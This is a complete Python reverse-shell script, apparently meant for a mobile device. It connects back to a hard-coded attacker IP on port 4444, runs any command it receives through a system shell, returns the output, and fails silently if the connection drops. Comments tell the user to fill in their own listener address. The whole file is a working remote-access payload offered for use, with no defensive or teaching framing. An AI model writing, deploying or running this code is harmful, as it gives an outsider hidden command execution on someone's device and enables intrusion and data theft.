import socket
import subprocess
import os

# Put the ATTACKER'S IP address here (e.g., your laptop's local Wi-Fi IP)
ATTACKER_IP = "192.168.1.100" 
PORT = 4444

def connect_back():
    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        # Connect to the attacker's listener
        client.connect((ATTACKER_IP, PORT))
        
        while True:
            # Receive command from attacker
            command = client.recv(1024).decode()
            
            if command.lower() == 'exit':
                break
                
            # Execute the command on the mobile device's OS
            if command.startswith("cd "):
                try:
                    os.chdir(command[3:])
                    client.send(b"Changed directory")
                except Exception as e:
                    client.send(str(e).encode())
            else:
                # Run the command and capture the output
                output = subprocess.run(command, shell=True, capture_output=True, text=True)
                response = output.stdout + output.stderr
                client.send(response.encode() if response else b"Command executed silently.")
                
    except Exception as e:
        pass # Silently fail if connection drops
    finally:
        client.close()

if __name__ == "__main__":
    connect_back()